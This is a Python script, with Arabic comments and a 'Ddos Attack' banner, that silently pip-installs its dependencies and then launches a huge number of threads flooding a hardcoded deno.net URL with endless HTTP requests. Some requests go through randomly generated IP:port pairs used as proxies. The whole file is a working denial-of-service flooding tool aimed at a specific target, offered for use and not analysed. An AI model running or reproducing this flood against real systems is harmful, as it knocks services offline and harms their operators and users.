import subprocess
import sys

# دالة للتثبيت التلقائي
def install_and_import(package, module=None):
    try:
        if module:
            __import__(module)
        else:
            __import__(package)
    except ImportError:
        print(f"\033[1;33m[!] جاري تثبيت المكتبة: {package} ...\033[0m")
        subprocess.check_call([sys.executable, "-m", "pip", "install", package])
        print(f"\033[1;32m[✓] تم تثبيت المكتبة: {package}\033[0m")
        if module:
            globals()[module] = __import__(module)
        else:
            globals()[package] = __import__(package)

# المكتبات الخارجية المطلوبة
install_and_import("user_agent")
install_and_import("pyfiglet")

# الاستيراد بعد التأكد
from datetime import datetime
import socket
import threading
import urllib.request
import argparse
import random
from user_agent import generate_user_agent
from urllib.request import ProxyHandler, build_opener
from pyfiglet import Figlet

# ألوان
F = '\033[1;32m'
Z = '\033[1;31m'
S = '\033[1;33m'
B = '\x1b[38;5;208m'

print(f"{F}[✓] جميع المكتبات مثبتة وجاهزة للاستخدام!{Z}")

fig = Figlet(font='slant')
logo = fig.renderText(f'Ddos Attack')

print(logo)
def linked():
    sg = ('2')
    if sg == '1':
        for _ in range(50000):
            threading.Thread(target=AttackMahos).start()
    elif sg == '2':
        for _ in range(500000000000):
            threading.Thread(target=ProxyAttack).start()

def AttackMahos():
    while True:
        headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-us,en;q=0.5',
            'Accept-Encoding': 'gzip,deflate',
            'Accept-Charset': 'ISO-8859-1,utf-8;q=0.7,*;q=0.7',
            'Keep-Alive': '115',
            'Connection': 'keep-alive',
            'User-Agent': generate_user_agent()
        }
        try:
            req = urllib.request.urlopen(
                urllib.request.Request(url, headers=headers)
            )
            if req.status == 200:
                print(f'{F}GOOD Attack: {url}')
            else:
                print(f'{Z}BAD Attack: {url}')
        except:
            print(f'{S}DOWN: {url}')
def ProxyAttack():
    while True:
        ip = ".".join(str(random.randint(0, 255)) for _ in range(4))
        pl = [19, 20, 21, 22, 23, 24, 25, 80, 53, 111, 110, 443, 8080, 139, 445, 512, 513, 514, 4444, 2049, 1524, 3306, 5900]
        port = random.choice(pl)
        proxy = ip + ":" + str(port)
        headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-us,en;q=0.5',
            'Accept-Encoding': 'gzip,deflate',
            'Accept-Charset': 'ISO-8859-1,utf-8;q=0.7,*;q=0.7',
            'Keep-Alive': '115',
            'Connection': 'keep-alive',
            'User-Agent': generate_user_agent()
        }
        try:
            proxy_handler = ProxyHandler({'http': 'http://' + proxy})
            opener = build_opener(proxy_handler)
            req = opener.open(urllib.request.Request(url, headers=headers))
            if req.status == 200:
                print(f'{F}GOOD Attack: {url} | {proxy}')
            else:
                print(f'{Z}BAD Attack: {url} | {proxy}')
        except:
            print(f'{S}DOWN: {url} |')



url = ('https://ihhjjjh-x02rn86kw4ns.vvvvvhkj.deno.net/')
linked()
